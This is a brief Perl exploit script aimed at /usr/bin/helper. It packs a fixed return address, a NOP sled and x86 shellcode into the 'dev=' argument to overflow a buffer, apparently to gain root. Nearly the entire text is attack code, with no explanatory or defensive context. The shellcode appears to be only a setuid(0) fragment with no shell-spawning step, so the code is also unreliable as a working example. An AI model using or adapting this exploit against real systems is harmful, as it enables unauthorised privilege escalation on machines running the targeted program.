#!/usr/bin/perl
my $shellcode = "\x31\xc0\x31\xdb\xb0\x17\xcd\x80\x31\xdb\x89\xd8";
my $nop = "\x90";
my $ret = pack('l', 0x0808c82c);
my $buf = $ret . ($nop x 150) . $shellcode;
exec("/usr/bin/helper", "dev=$buf");
